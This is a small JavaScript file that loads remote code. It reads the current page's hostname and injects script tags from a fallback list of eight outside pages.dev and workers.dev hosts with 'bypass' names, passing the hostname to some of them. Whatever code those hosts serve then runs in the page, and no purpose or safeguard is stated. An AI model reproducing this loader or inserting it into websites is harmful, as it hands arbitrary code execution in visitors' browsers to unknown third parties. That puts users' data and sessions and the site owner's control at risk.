(function () {
    var h = encodeURIComponent(location.hostname),
        s = [
            'https://rabindrabypass.pages.dev/r.js',
            'https://bhootbypass.pages.dev/r.js',
            'https://rabindrabypass2.pages.dev/r.js',
            'https://rabindrabypass3.pages.dev/r.js',
            'https://rabindrabypassofc.rabindra-bypass-ofc.workers.dev/?host=' + h,
            'https://bhootbypass.redbhoot505.workers.dev/?host=' + h,
            'https://rabindrabypass.rabindrabypass2.workers.dev/?host=' + h,
            'https://rabindrabypass.rabindrabypass3.workers.dev/?host=' + h
        ],
        i = 0;

    function g() {
        var parent = document.head || document.documentElement;
        if (!parent || i >= s.length) return;
        var e = document.createElement('script');
        e.src = s[i++];
        e.onerror = function () {
            e.remove();
            g();
        };
        parent.appendChild(e);
    }

    g();
})();
